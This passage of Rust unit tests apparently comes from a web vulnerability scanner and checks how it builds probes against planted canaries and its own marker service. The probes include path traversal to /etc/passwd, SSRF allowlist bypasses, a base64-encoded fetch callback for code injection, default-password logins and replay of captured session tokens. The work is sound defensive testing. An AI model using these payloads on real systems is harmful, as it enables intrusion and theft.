        assert!(benign_from_verified_ssrf(&parameter, "http://public/x").is_some());
        // An ordinary path that never carried the attacker's authority is not one.
        let mut other = verified("//cdn.example/asset".to_owned());
        other.signal = Signal::ServiceReached(token.to_owned());
        assert!(fixed_upstream_benign_from_verified_ssrf(&other, "x").is_none());
    }

    #[test]
    fn an_appended_file_canary_is_human_readable_in_every_json_field() {
        let canary = Canary::new("18eb-example".to_owned());
        let document: serde_json::Value =
            serde_json::from_str(&canary.planted_dir_document()).unwrap();
        for field in [
            "id", "name", "title", "value", "data", "content", "message", "text",
        ] {
            assert_eq!(document[field], "CANARY 18eb-example");
        }
    }

    #[test]
    fn a_registration_post_carries_the_mined_account_fields() {
        let fields = vec![
            "cpassword".to_owned(),
            "name".to_owned(),
            "password".to_owned(),
            "role".to_owned(),
        ];
        let attempt = registration_post("/register", "a@b.test", "Pw1!", &fields);
        let body: serde_json::Value =
            serde_json::from_str(attempt.body.as_deref().unwrap()).unwrap();
        assert_eq!(body["cpassword"], "Pw1!");
        assert_eq!(body["name"], "a@b.test");
        assert_eq!(body["password"], "Pw1!");
        assert_eq!(body["passwordRepeat"], "Pw1!");
        assert!(body.get("role").is_none());
        // The form twin carries the same fields.
        let form = urlencoded_twin(&attempt).unwrap();
        assert!(form.body.as_deref().unwrap().contains("cpassword=Pw1%21"));
    }

    #[test]
    fn auth_bootstrap_extracts_the_session_token_and_replays_it_authenticated() {
        // A login response returns a compact JWT under a nested `authentication.token` key; the
        // bootstrap pulls the three-part token out whatever key wraps it, and ignores a short dotted
        // string that is not a token.
        let body = r#"{"authentication":{"token":"eyJhbGci.eyJkYXRh.c2ln","bid":6}}"#;
        assert_eq!(
            extract_bearer_token(body).as_deref(),
            Some("eyJhbGci.eyJkYXRh.c2ln")
        );
        assert_eq!(
            extract_bearer_token(r#"{"msg":"Invalid email or password."}"#),
            None
        );

        // The minted token rides back to the gated request under the handler's own cookie (and the
        // bearer header), and a JSON-body attempt gains a form-urlencoded twin for a route whose JSON
        // parser is mounted after it.
        let attempt = Attempt {
            verb: "POST",
            target: "/profile/image/url".to_owned(),
            body: Some(r#"{"imageUrl":"http://jss-marker/tok"}"#.to_owned()),
            headers: vec![("Content-Type".to_owned(), "application/json".to_owned())],
            signal: Signal::ServiceReached("tok".to_owned()),
        };
        let with = with_session(
            &attempt,
            "token=eyJhbGci.eyJkYXRh.c2ln",
            "eyJhbGci.eyJkYXRh.c2ln",
            &[],
        );
        assert!(
            with.headers
                .iter()
                .any(|(k, v)| k == "Cookie" && v == "token=eyJhbGci.eyJkYXRh.c2ln")
        );
        assert!(
            with.headers
                .iter()
                .any(|(k, v)| k == "Authorization" && v == "Bearer eyJhbGci.eyJkYXRh.c2ln")
        );
        // A gate that reads no cookie gets none, and not one without a name.
        let with_a_header_only = with_session(&attempt, "", "eyJhbGci.eyJkYXRh.c2ln", &[]);
        assert!(
            with_a_header_only
                .headers
                .iter()
                .all(|(name, _)| name != "Cookie")
        );
        let form = urlencoded_twin(&with).expect("flat JSON object converts to a form body");
        assert_eq!(
            form.body.as_deref(),
            Some("imageUrl=http%3A%2F%2Fjss-marker%2Ftok")
        );
        assert!(
            form.headers
                .iter()
                .any(|(k, v)| k == "Content-Type" && v == "application/x-www-form-urlencoded")
        );
        // The form twin keeps the attached session, so it too reaches the authenticated sink.
        assert!(form.headers.iter().any(|(k, _)| k == "Cookie"));
    }

    #[test]
    fn framework_login_session_is_captured_from_set_cookie_and_carried_back() {
        // A login's `Set-Cookie` issuing a session is the credential carried back, with the others that
        // a browser keeps behind it; a cleared cookie is none of them.
        let cookies = vec![
            "theme=dark; Path=/".to_owned(),
            "old=; Path=/; Max-Age=0".to_owned(),
            "auth_token=eyJhbGci.eyJkYXRh.c2ln; Path=/; HttpOnly; SameSite=Lax".to_owned(),
        ];
        assert_eq!(
            session_cookie_pair(&cookies).as_deref(),
            Some("auth_token=eyJhbGci.eyJkYXRh.c2ln; theme=dark")
        );
        // The token of a CSRF check has a name like a session's, and is none.
        let both = [
            "XSRF-TOKEN=ab12; Path=/",
            "accessToken=s%3Aone.two; HttpOnly",
        ]
        .map(str::to_owned);
        assert_eq!(
            session_cookie_pair(&both).as_deref(),
            Some("accessToken=s%3Aone.two; XSRF-TOKEN=ab12")
        );
        let [alone, _] = both;
        assert_eq!(session_cookie_pair(&[alone]), None);
        // Only a cleared/empty cookie present: nothing to carry.
        assert_eq!(session_cookie_pair(&["sid=; Max-Age=0".to_owned()]), None);

        // The captured cookie rides back verbatim on the gated request, with no forged bearer header.
        let attempt = Attempt {
            verb: "POST",
            target: "/api/oauth/x/api-key".to_owned(),
            body: Some(r#"{"baseUrl":"http://jss-marker/tok"}"#.to_owned()),
            headers: vec![("Content-Type".to_owned(), "application/json".to_owned())],
            signal: Signal::ServiceReached("tok".to_owned()),
        };
        let with = with_cookie(&attempt, "auth_token=eyJhbGci.eyJkYXRh.c2ln");
        assert!(
            with.headers
                .iter()
                .any(|(k, v)| k == "Cookie" && v == "auth_token=eyJhbGci.eyJkYXRh.c2ln")
        );
        assert!(!with.headers.iter().any(|(k, _)| k == "Authorization"));

        // The default-credential login body carries a password field the login handler reads, and the
        // public first-run default leads the list.
        assert_eq!(default_login_passwords().first().copied(), Some("123456"));
        let login = default_login_post("/api/auth/login", "123456");
        assert_eq!(login.verb, "POST");
        assert!(
            login
                .body
                .as_deref()
                .unwrap()
                .contains("\"password\":\"123456\"")
        );
    }

    #[test]
    fn a_string_literal_guard_sibling_serializes_as_a_json_string() {
        // A selector the handler compares against a string literal (`req.body.makenew == "true"`) must
        // ride the body as the string `"true"`, not the JSON boolean `true`: `true == "true"` is false,
        // so a boolean would miss the branch that provisions the sink's resource. Arrays stay
        // structured for `.isArray()`, and numbers stay numeric.
        let body = json_object_fields(
            "tempId",
            "../../etc/passwd",
            &[
                ("makenew".to_owned(), "true".to_owned()),
                ("tags".to_owned(), "[\"jsspector\"]".to_owned()),
                ("limit".to_owned(), "5".to_owned()),
            ],
        );
        assert!(body.contains("\"makenew\":\"true\""), "{body}");
        assert!(body.contains("\"tags\":[\"jsspector\"]"), "{body}");
        assert!(body.contains("\"limit\":5"), "{body}");
    }

    #[test]
    fn an_object_in_text_stays_text_in_a_json_body() {
        // A handler that does `JSON.parse(req.body.message)` needs the text of an object, where one
        // whose validator asks for an object needs the object.
        let body = json_object_fields(
            "target",
            "x",
            &[
                ("message".to_owned(), OBJECT_TEXT.to_owned()),
                ("options".to_owned(), "{}".to_owned()),
            ],
        );
        assert!(body.contains("\"message\":\"{ }\""), "{body}");
        assert!(body.contains("\"options\":{}"), "{body}");
    }

    #[test]
    fn a_climbed_read_has_an_absolute_variant_placed_the_same_way() {
        let canary = Canary::new("jsstest".to_owned());
        for (path, entry, carried) in [
            (
                "/photos/original/{id}",
                Entry::PathParam("id".to_owned()),
                "/photos/original/",
            ),
            ("/file", Entry::Query("name".to_owned()), "/file?"),
        ] {
            let p = probe(VulnClass::PathTraversal, path, entry);
            let oracles = read_oracle(&p, &canary, 1);
            let climbed = oracles
                .iter()
                .find(|oracle| oracle.present_value.starts_with("../"))
                .expect("a climbing read oracle");
            let variant = absolute_read_variant(&p, climbed).expect("an absolute variant");
            assert!(!variant.present_value.contains(".."), "{variant:?}");
            assert_eq!(
                variant.present_value,
                format!("/{}", climbed.present_value.trim_start_matches("../"))
            );
            assert!(variant.absent_value.starts_with('/') && !variant.absent_value.contains(".."));
            assert!(
                variant.present.target.starts_with(carried),
                "{}",
                variant.present.target
            );
            assert!(
                !variant.present.target.contains(".."),
                "{}",
                variant.present.target
            );
            assert_eq!(variant.proof, climbed.proof);
            // An oracle that never climbed has nothing to rewrite.
            let absolute = oracles
                .iter()
                .find(|oracle| oracle.present_value.starts_with('/'));
            if let Some(absolute) = absolute {
                assert!(absolute_read_variant(&p, absolute).is_none());
            }
        }
    }

    #[test]
    fn a_field_of_a_known_type_is_written_as_the_body_takes_it() {
        let canary = Canary::new("tok".to_owned());
        let bodies = |class: VulnClass, change: fn(&mut Probe)| -> Vec<String> {
            let mut probe = probe(class, "/api/files", Entry::Body(Some("file".to_owned())));
            probe.method = Method::Post;
            let typed = [
                ("folderId", serde_json::json!("12")),
                ("public", serde_json::json!(true)),
            ];
            probe.siblings = typed
                .map(|(name, value)| (name.to_owned(), json_member(&value)))
                .into();
            change(&mut probe);
            let attempts = attempts(&probe, &canary, 1).into_iter();
            attempts.filter_map(|attempt| attempt.body).collect()
        };
        let whole = |bodies: Vec<String>, wanted: [&str; 2]| {
            assert!(!bodies.is_empty());
            for body in bodies {
                assert!(!body.contains(JSON_MEMBER), "{body:?}");
                assert!(wanted.iter().all(|part| body.contains(part)), "{body}");
            }
        };
        // The parts of an upload are words.
        let part = [
            "name=\"folderId\"\r\n\r\n12\r\n",
            "name=\"public\"\r\n\r\ntrue\r\n",
        ];
        whole(bodies(VulnClass::UnrestrictedUpload, |_| {}), part);
        let json = ["\"folderId\":\"12\"", "\"public\":true"];
        whole(bodies(VulnClass::MassAssignment, |_| {}), json);
        whole(bodies(VulnClass::Ssrf, |_| {}), json);
        // The value goes into the path, and the fields that were beside it are the whole body.
        let beside = |probe: &mut Probe| {
            probe.entry = Entry::Query("file".to_owned());
            probe.body_requires = std::mem::take(&mut probe.siblings);
        };
        whole(bodies(VulnClass::Ssrf, beside), json);
        assert_eq!(member_words("plain"), "plain");
    }

    pub(in crate::verify) fn probe(class: VulnClass, path: &str, entry: Entry) -> Probe {
        Probe {
            method: Method::Get,
            path: path.to_owned(),
            entry,
            class,
            siblings: Vec::new(),
            gate_paths: Vec::new(),
            url_query_params: Vec::new(),
            read_suffix: None,
            read_filename_suffix: None,
            envelope: None,
            doc_envelope: None,
            lists_dir: false,
            removes: false,
            removes_dir: false,
            creates: false,
            archive_upload: false,
            appended_param: None,
            path_fillers: Vec::new(),
            body_requires: Vec::new(),
            body_object: false,
            body_query_override: None,
            sql: None,
            sql_value: None,
            array_element: false,
            appended_fields: Vec::new(),
            removed_child_marker: None,
            proto_pollution: None,
            alt_paths: Vec::new(),
            auth: None,
            multipart: None,
            through: Through::Nothing,
            cmd_quote: None,
            cmd_dir_segment: false,
            nosql_lookup: false,
            nosql_inserts_before_sink: false,
            nosql_mutates: false,
            decode_base64: None,
            allow_tokens: Vec::new(),
            loose_check: None,
            stored_write: None,
            query_dispatch: Vec::new(),
            text_wrap: None,
            mcp: None,
            element_body: None,
            token_forge: None,
            page: None,
        }
    }

    #[test]
    fn an_ssrf_fix_control_uses_a_working_public_url() {
        let p = probe(VulnClass::Ssrf, "/proxy", Entry::Query("url".to_owned()));
        let attempt = benign(&p);
        assert_eq!(attempt.target, "/proxy?url=https%3A%2F%2Fexample.com%2F");
    }

    #[test]
    fn a_base64_decoded_code_injection_rides_an_esm_safe_callback() {
        // A code-injection sink whose input is base64-decoded before `eval`: every payload must be
        // base64-encoded so the handler's decode reconstructs it, and at least one payload must use the
        // global `fetch` (available in an ES module, which has no `require`) so the proof is seen in an
        // ESM app. The decoded callback is confirmed out of band at the marker service.
        let canary = Canary::new("tok".to_owned());
        let mut p = probe(VulnClass::CodeInjection, "/api", Entry::Url);
        p.url_query_params = vec!["c".to_owned()];
        p.decode_base64 = Some(false);
        let a = attempts(&p, &canary, 1);
        // The ESM-safe callback decodes to a `fetch` to the marker service carrying this probe's token.
        let want_callback = base64(
            format!(
                "fetch('http://{}/{}')",
                MARKER_HOST,
                canary.service_token(1)
            )
            .as_bytes(),
            false,
        );
        let callback = a
            .iter()
            .find(|att| att.target == format!("/api?c={}", encode(&want_callback)))
            .expect("the fetch callback rides the mined query parameter, base64-encoded");
        assert_eq!(
            callback.signal,
            Signal::ServiceReached(canary.service_token(1))
        );
        // No attempt carries a raw, un-encoded payload: a handler that base64-decodes would never
        // see it as code.
        assert!(
            a.iter()
                .all(|att| !att.target.contains("fetch(") && !att.target.contains("require(")),
            "payloads must be base64-encoded before entering the request"
        );
    }

    #[test]
    fn an_envelope_ssrf_packs_the_marker_url_into_the_decoded_object() {
        use super::super::plan::Envelope;
        let canary = Canary::new("tok".to_owned());
        let mut p = probe(
            VulnClass::Ssrf,
            "/proxy/translated/{id}.srt",
            Entry::PathParam("id".to_owned()),
        );
        p.envelope = Some(Envelope {
            field: "url".to_owned(),
            siblings: vec!["from".to_owned(), "to".to_owned()],
            url_safe: true,
        });
        let a = attempts(&p, &canary, 1);
        assert_eq!(a.len(), 1);
        let seg = a[0]
            .target
            .strip_prefix("/proxy/translated/")
            .and_then(|s| s.strip_suffix(".srt"))
            .expect("payload fills the route's {id} slot");
        // The segment is the base64url envelope carrying the marker URL under `url`, with the
        // handler's other required members present so its presence guard passes.
        let expected = base64(
            format!(
                "{{\"url\":\"{}\",\"from\":\"{ENVELOPE_PLACEHOLDER}\",\"to\":\"{ENVELOPE_PLACEHOLDER}\"}}",
                canary.service_url(1)
            )
            .as_bytes(),
            true,
        );
        assert_eq!(seg, expected);
        // base64url is a single clean path segment (no `/`, no `=` padding).
        assert!(!seg.contains('/') && !seg.contains('='));
        assert_eq!(a[0].signal, Signal::ServiceReached(canary.service_token(1)));
    }

    #[test]
    fn a_non_body_payload_can_carry_a_minimal_body_object() {
        let mut p = probe(
            VulnClass::PathTraversal,
            "/files",
            Entry::Query("name".to_owned()),
        );
        p.method = Method::Put;
        p.body_object = true;

        let attempt = place(&p, "PUT", "../marker", Signal::InResponse);

        assert_eq!(attempt.body.as_deref(), Some("{}"));
        assert_eq!(
            attempt.headers,
            vec![("Content-Type".to_owned(), "application/json".to_owned())]
        );
    }

    #[test]
    fn an_overwrite_oracle_tries_the_primary_and_sibling_routes() {
        let canary = Canary::new("token".to_owned());
        let mut p = probe(
            VulnClass::PathTraversal,
            "/api/settings/layermenu",
            Entry::Query("mapFile".to_owned()),
        );
        p.method = Method::Put;
        p.body_object = true;
        p.alt_paths = vec!["/api/settings/mapsettings".to_owned()];

        let oracle = overwrite_oracle(&p, &canary, 7).unwrap();

        assert_eq!(oracle.present.len(), 2);
        assert_eq!(oracle.present[0].body.as_deref(), Some("{}"));
        assert!(
            oracle.present[0]
                .target
                .starts_with("/api/settings/layermenu?mapFile=")
        );
        assert!(
            oracle.present[1]
                .target
                .starts_with("/api/settings/mapsettings?mapFile=")
        );
        assert_ne!(oracle.target_path, oracle.control_path);
        assert_eq!(oracle.planted, "{\"a\":1}");
    }

    #[test]
    fn a_listing_is_replayed_with_the_entry_of_its_own_proof() {
        let canary = Canary::new("jsstest".to_owned());
        assert_eq!(canary.listing_nonce(&canary.listing_token(1), 2), Some(1));
        assert_eq!(canary.listing_nonce(&canary.listing_token(2), 2), Some(2));
        assert_eq!(canary.listing_nonce(&canary.listing_token(3), 2), None);
        assert_eq!(canary.listing_nonce("jsstest-1", 2), None);
    }

    #[test]
    fn a_query_directory_listing_climbs_to_the_planted_dir() {
        let canary = Canary::new("tok".to_owned());
        // `app.all('/files', ...)` reads `req.query.path` and lists it with `fs.readdirSync`; the
        // tainted input is a query field, not a route parameter.
        let mut p = probe(
            VulnClass::PathTraversal,
            "/files",
            Entry::Query("path".to_owned()),
        );
        p.lists_dir = true;
        let a = attempts(&p, &canary, 3);
        assert!(
            !a.is_empty(),
            "a query-sourced listing sink yields climbing attempts"
        );
        // The absolute form leads, followed by climbing variants. Every attempt targets the planted
        // canary directory and proves itself by the token-named entry surfacing in the response.
        for (index, attempt) in a.iter().enumerate() {
            assert!(attempt.target.starts_with("/files?path="));
            let value = attempt
                .target
                .strip_prefix("/files?path=")
                .and_then(|s| s.split('&').next())
                .expect("the payload rides the query field");
            assert!(value.ends_with(&encode(PLANTED_DIR)));
            if index == 0 {
                assert!(value.starts_with("%2Ftmp%2F"));
            } else {
                assert!(value.contains(".."));
            }
            assert_eq!(
                attempt.signal,
                Signal::ResponseContains(canary.listing_token(3))
            );
        }
        // The deepest climb reaches the filesystem root where the canary directory is planted.
        assert!(a.iter().any(|at| at.target.contains(&"..%2F".repeat(12))));
    }

    #[test]
    fn a_delete_oracle_climbs_outside_the_base_with_a_surviving_control() {
        let canary = Canary::new("tok".to_owned());
        // A removal sink that appends a fixed segment after the tainted route parameter.
        let mut p = probe(
            VulnClass::PathTraversal,
            "/deploy/skills/{platform}",
            Entry::PathParam("platform".to_owned()),
        );
        p.method = Method::Delete;
        p.read_suffix = Some("SKILL.md".to_owned());
        p.removes = true;
        let oracle =
            delete_oracle(&p, &canary, 7).expect("a path-param removal sink has an oracle");
        // The target sits outside the base directory (under the planted-canary root) and ends in the
        // handler's own appended segment; the control is a sibling the request never names.
        let target = &oracle.targets[0].path;
        assert!(target.starts_with(&format!("/tmp/{PLANTED_DIR}/")));
        assert!(target.ends_with("/SKILL.md"));
        assert!(oracle.control_path.starts_with(&oracle.dir));
        assert_ne!(*target, oracle.control_path);
        assert_eq!((oracle.targets.len(), oracle.present.len()), (1, 1));
        // The present request places a climbing value as a single percent-encoded segment, so the
        // `/`-bearing traversal survives route matching.
        assert_eq!(oracle.present[0].verb, "DELETE");
        let seg = oracle.present[0]
            .target
            .strip_prefix("/deploy/skills/")
            .expect("payload fills the route slot");
        assert!(seg.contains("..%2F") && !seg.contains('/'));
    }

    #[test]
    fn a_delete_oracle_names_the_leaf_through_an_appended_body_field() {
        let canary = Canary::new("tok".to_owned());
        // A removal sink `path.join(base, type, id)`: the tainted body field `type` is only a
        // directory prefix, and the attacker-controlled sibling `id` spells the terminal leaf.
        let mut p = probe(
            VulnClass::PathTraversal,
            "/api/local/tags/remove",
            Entry::Body(Some("type".to_owned())),
        );
        p.removes = true;
        p.siblings = vec![("id".to_owned(), "jsspector".to_owned())];
        p.appended_fields = vec!["id".to_owned()];
        let oracle =
            delete_oracle(&p, &canary, 7).expect("an appended-field removal sink has an oracle");
        // The planted target is the leaf named by the appended field, not the tainted directory.
        let target = &oracle.targets[0].path;
        assert!(target.starts_with(&format!("/tmp/{PLANTED_DIR}/")));
        assert!(target.ends_with("/target"));
        assert!(oracle.control_path.starts_with(&oracle.dir));
        assert_ne!(*target, oracle.control_path);
        assert_eq!((oracle.targets.len(), oracle.present.len()), (1, 1));
        // The tainted field climbs only to the planted directory (it does not itself end the path),
        // and the appended field carries the leaf name, so the join resolves to the planted target.
        let body = oracle.present[0]
            .body
            .clone()
            .expect("a body probe sends JSON");
        assert!(body.contains("\"id\":\"target\""));
        assert!(!body.contains("\"id\":\"jsspector\""));
        assert!(body.contains(&format!("{PLANTED_DIR}/jss-del-tok-7\"")));
        assert!(!body.contains("/target\""));
    }

    #[test]
    fn a_delete_oracle_plants_a_matching_child_for_an_enumerated_removal() {
        let canary = Canary::new("tok".to_owned());
        // A removal that enumerates children of the tainted directory and deletes those matching a
        // `.png` filter: the climbed path must be planted as a directory holding a matching child
        // (the target), and the appended directory segment must be numeric-safe so a `Number(...)`
        // coercion does not reject it.
        let mut p = probe(
            VulnClass::PathTraversal,
            "/save",
            Entry::Body(Some("id".to_owned())),
        );
        p.removes = true;
        p.appended_fields = vec!["version".to_owned()];
        p.removed_child_marker = Some(".png".to_owned());
        let oracle =
            delete_oracle(&p, &canary, 7).expect("an enumerated-removal sink has an oracle");
        // The target is a filter-matching child inside the enumerated directory; the control is a
        // sibling outside it, so it is never listed and survives.
        let target = &oracle.targets[0].path;
        assert!(target.ends_with("/jss-del-target.png"));
        assert!(target.contains("jss-del-tok-7/0/"));
        assert!(oracle.control_path.ends_with("/jss-del-keep"));
        assert!(!oracle.control_path.starts_with(&format!("{}/", oracle.dir)));
        assert_ne!(*target, oracle.control_path);
        assert_eq!((oracle.targets.len(), oracle.present.len()), (1, 1));
        // The appended directory segment is pinned to a numeric-safe value in the body.
        let body = oracle.present[0]
            .body
            .clone()
            .expect("a body probe sends JSON");
        assert!(body.contains("\"version\":0"));
        assert!(body.contains(&format!("{PLANTED_DIR}/jss-del-tok-7\"")));
    }

    #[test]
    fn a_delete_oracle_plants_the_ending_that_code_appends_and_a_folder() {
        let canary = Canary::new("tok".to_owned());
        let mut p = probe(
            VulnClass::PathTraversal,
            "/profiles/{id}",
            Entry::PathParam("id".to_owned()),
        );
        p.method = Method::Delete;
        p.removes = true;
        p.read_filename_suffix = Some(".profile".to_owned());
        let oracle = delete_oracle(&p, &canary, 7).unwrap();
        let names: Vec<&str> = oracle
            .targets
            .iter()
            .map(|it| it.path.rsplit('/').next().unwrap())
            .collect();
        assert_eq!(names[..3], ["target", "target.profile", "target.json"]);
        let folders: Vec<&Planted> = oracle.targets.iter().filter(|it| it.folder).collect();
        assert_eq!(folders.len(), 1);
        assert!(folders[0].path.ends_with("jss-del-tok-7/folder"));
        let asked: Vec<bool> = ["target", "folder"]
            .iter()
            .zip(&oracle.present)
            .map(|(name, attempt)| attempt.target.ends_with(&format!("%2F{name}")))
            .collect();
        assert_eq!(asked, [true, true]);
        // `fs.rmdir` takes an empty folder only.
        p.removes_dir = true;
        let oracle = delete_oracle(&p, &canary, 7).unwrap();
        assert_eq!((oracle.targets.len(), oracle.targets[0].folder), (1, true));
    }

    #[test]
    fn a_query_traversal_climbs_from_several_depths() {
        let canary = Canary::new("abc123".to_owned());
        let a = attempts(
            &probe(
                VulnClass::PathTraversal,
                "/api/files",
                Entry::Query("name".to_owned()),
            ),
            &canary,
            0,
        );
        assert!(a.iter().all(|x| x.target.starts_with("/api/files?name=")));
        assert!(a.iter().any(|x| {
            matches!(&x.signal, Signal::ResponseContains(expected)
                if expected == "root:x:0:0:root:")
                && x.target.contains("etc")
                && x.target.contains("passwd")
        }));
        // The canary secret is content only. Echoing a requested URL cannot verify the read.
        assert!(a.iter().all(|x| !x.target.contains("abc123")));
        assert!(a.len() >= 4);
    }

    #[test]
    fn a_traversal_read_offers_extension_suffixed_payloads_for_an_extension_gated_sink() {
        let canary = Canary::new("abc123".to_owned());
        let a = attempts(
            &probe(
                VulnClass::PathTraversal,
                "/modbus/fc/1",
                Entry::Body(Some("mapPath".to_owned())),
            ),
            &canary,
            0,
        );
        let name = canary.planted_file();
        let name = name.trim_start_matches('/');
        // A handler that requires the path to end in `.json` before opening it is still reached: a
        // climbing payload whose value ends in `.json` points at the planted canary (planted under
        // each common extension), and its content read is the proof.
        assert!(
            a.iter().any(|x| {
                x.body
                    .as_deref()
                    .is_some_and(|b| b.contains(&format!("{name}.json")))
                    && x.signal == Signal::InResponse
            }),
            "no .json-suffixed traversal attempt: {a:?}"
        );
        assert!(
            a.iter().any(|x| {
                x.body
                    .as_deref()
                    .is_some_and(|b| b.contains("/tmp/jss-canary-read.wav"))
                    && x.signal == Signal::InResponse
            }),
            "no absolute media-suffixed attempt: {a:?}"
        );
        // The bare-name payloads (no extension guard) remain, so a sink with no extension check is
        // still covered.
        assert!(a.iter().any(|x| {
            x.body
                .as_deref()
                .is_some_and(|b| b.contains(name) && !b.contains(&format!("{name}.")))
        }));
    }

    #[test]
    fn a_body_ssrf_targets_the_marker_service() {
        let canary = Canary::new("tok".to_owned());
        let a = attempts(
            &probe(
                VulnClass::Ssrf,
                "/fetch",
                Entry::Body(Some("url".to_owned())),
            ),
            &canary,
            0,
        );
        assert_eq!(a.len(), 1);
        assert_eq!(a[0].signal, Signal::ServiceReached("tok-0".to_owned()));
        assert_eq!(
            a[0].body.as_deref(),
            Some("{\"url\":\"http://jss-marker/tok-0\"}")
        );
    }

    #[test]
    fn a_url_that_a_pattern_only_reads_parts_of_is_also_sent_bare() {
        // `url.match(/videos\.example\/(\w+)\/?$/)` picks out an id for one platform, and any
        // other URL is fetched as it came.
        let canary = Canary::new("tok".to_owned());
        let mut p = probe(
            VulnClass::Ssrf,
            "/preview",
            Entry::Body(Some("url".to_owned())),
        );
        p.text_wrap = Some(TextWrap {
            prefix: "videos.example/".to_owned(),
            suffix: "/".to_owned(),
        });
        let bodies: Vec<String> = attempts(&p, &canary, 0)
            .into_iter()
            .filter_map(|attempt| attempt.body)
            .collect();
        // Wrapped first, for a handler that cuts its URL out of that text; then as it is.
        assert_eq!(
            bodies,
            [
                "{\"url\":\"videos.example/http://jss-marker/tok-0/\"}",
                "{\"url\":\"http://jss-marker/tok-0\"}",
            ]
        );
    }

    #[test]
    fn a_substring_allowlisted_ssrf_carries_the_token_without_losing_the_marker_host() {
        // The image-proxy shape: a query-sourced SSRF whose handler requires the URL to *contain*
        // `google.com`. Each bypass variant must still land at the marker (carry the marker host and the
        // probe token) while embedding the allow token, and the out-of-band signal is unchanged.
        let canary = Canary::new("tok".to_owned());
        let mut p = probe(
            VulnClass::Ssrf,
            "/api/proxy-image",
            Entry::Query("url".to_owned()),
        );
        p.allow_tokens = vec!["google.com".to_owned()];
        let a = attempts(&p, &canary, 0);
        // The userinfo variant keeps the marker as host and begins `http://google.com@`, so a substring
        // *or* prefix allowlist passes and the request still reaches the marker carrying this token.
        let userinfo = attempts_with_url(&a, "http://google.com@jss-marker/tok-0");
        assert!(userinfo.is_some(), "no userinfo bypass variant in {a:?}");
        assert_eq!(
            userinfo.unwrap().signal,
            Signal::ServiceReached("tok-0".to_owned())
        );
        // A query-carried and a fragment-carried variant also appear, covering substring and suffix
        // allowlists. Every marker-bound attempt still carries the probe token.
        assert!(attempts_with_url(&a, "http://jss-marker/tok-0?jss_allow=google.com").is_some());
        assert!(attempts_with_url(&a, "http://jss-marker/tok-0#google.com").is_some());
        // The bare marker URL stays, so a mis-mined gate that does not actually block still reproduces.
        assert!(attempts_with_url(&a, "http://jss-marker/tok-0").is_some());
    }

    /// The attempt whose query carries `url` decoded to exactly `want` (the planner percent-encodes the
    /// value into `?url=`, so compare against the decoded form).
    fn attempts_with_url<'a>(attempts: &'a [Attempt], want: &str) -> Option<&'a Attempt> {
        let needle = format!("url={}", encode(want));
        attempts.iter().find(|a| a.target.contains(&needle))
    }

    #[test]
    fn a_registered_callback_replaces_the_private_marker_hostname() {
        let host = format!("{}.callback.satori.ci", "a".repeat(32));
        let canary = Canary::new("run".to_owned()).with_callback_host(Some(host.clone()));
        assert_eq!(canary.marker_host(), host);
        assert_eq!(canary.marker_scheme(), "https");
        assert_eq!(canary.service_url(2), format!("https://{host}/run-2"));
    }

    #[test]
    fn an_isolated_marker_stays_the_target_when_a_public_callback_is_registered() {
        let host = format!("{}.callback.satori.ci", "a".repeat(32));
        let canary = Canary::new("run".to_owned())
            .with_callback_host(Some(host))
            .with_marker_host(Some("0x7f000001:4321".to_owned()));
        assert_eq!(canary.marker_host(), "0x7f000001:4321");
        assert_eq!(canary.marker_scheme(), "http");
        assert_eq!(canary.service_url(2), "http://0x7f000001:4321/run-2");
    }

    #[test]
    fn a_local_ssrf_also_tries_a_dns_spelling_of_the_loopback_marker() {
        let callback = format!("{}.callback.satori.ci", "a".repeat(32));
        let canary = Canary::new("run".to_owned())
            .with_callback_host(Some(callback.clone()))
            .with_marker_host(Some("0x7f000001:4321".to_owned()));
        let attempts = attempts(
            &probe(
                VulnClass::Ssrf,
                "/fetch",
                Entry::Body(Some("url".to_owned())),
            ),
            &canary,
            2,
        );
        assert_eq!(attempts.len(), 3);
        assert!(
            attempts[0]
                .body
                .as_deref()
                .is_some_and(|body| body.contains("http://0x7f000001:4321/run-2"))
        );
        assert!(
            attempts[1]
                .body
                .as_deref()
                .is_some_and(|body| body.contains("http://lvh.me:4321/run-2"))
        );
        assert!(
            attempts[2]
                .body
                .as_deref()
                .is_some_and(|body| body.contains(&format!("https://{callback}/run-2")))
        );
    }

    #[test]
    fn a_header_ssrf_tries_the_url_and_the_host_shapes() {
        // The header may carry a whole URL, or just the destination host of a fixed-port request.
        let canary = Canary::new("tok".to_owned());
        let a = attempts(
            &probe(
                VulnClass::Ssrf,
                "/{any}",
                Entry::Header("wx-host".to_owned()),
            ),
            &canary,
            2,
        );
        assert_eq!(a.len(), 2);
        // URL shape: the full marker URL as the header value, route path a placeholder.
        assert_eq!(
            a[0].headers,
            vec![("wx-host".to_owned(), "http://jss-marker/tok-2".to_owned())]
        );
        // Host shape: the bare marker host as the header, the probe token riding the forwarded
        // route path.
        assert_eq!(
            a[1].headers,
            vec![("wx-host".to_owned(), "jss-marker".to_owned())]
        );
        assert_eq!(a[1].target, "/tok-2");
        assert!(
            a.iter()
                .all(|x| x.signal == Signal::ServiceReached("tok-2".to_owned()))
        );
    }

    #[test]
    fn a_header_ssrf_carries_the_sibling_headers_the_handler_forwards() {
        // The handler forwards another request header into the outbound request
        // (`headers: { Authorization: req.headers.authorization }`). Both SSRF shapes must send
        // that sibling header, or the outbound request errors on an `undefined` value before the
        // sink is reached.
        let canary = Canary::new("tok".to_owned());
        let mut p = probe(
            VulnClass::Ssrf,
            "/{any}",
            Entry::Header("backendurl".to_owned()),
        );
        p.siblings = vec![("authorization".to_owned(), "jsspector".to_owned())];
        let a = attempts(&p, &canary, 2);
        assert_eq!(a.len(), 2);
        for attempt in &a {
            assert!(
                attempt
                    .headers
                    .contains(&("authorization".to_owned(), "jsspector".to_owned())),
                "sibling header missing from {attempt:?}"
            );
            // The tainted header is still present exactly once.
            assert_eq!(
                attempt
                    .headers
                    .iter()
                    .filter(|(name, _)| name == "backendurl")
                    .count(),
                1
            );
        }
    }

    #[test]
    fn an_unnamed_body_tries_likely_fields() {
        let canary = Canary::new("tok".to_owned());
        let a = attempts(
            &probe(VulnClass::Ssrf, "/fetch", Entry::Body(None)),
            &canary,
            0,
        );
        assert_eq!(a.len(), 8);
        assert_eq!(a[0].body.as_deref(), Some("\"http://jss-marker/tok-0\""));
        assert!(a.iter().any(|attempt| {
            attempt.body.as_deref() == Some("{\"url\":\"http://jss-marker/tok-0\"}")
        }));
        assert!(a.iter().any(|attempt| {
            attempt.body.as_deref()
                == Some(
                    "{\"url\":\"http://jss-marker/tok-0\",\"filepath\":\"jsspector-placeholder\"}",
                )
        }));
    }

    #[test]
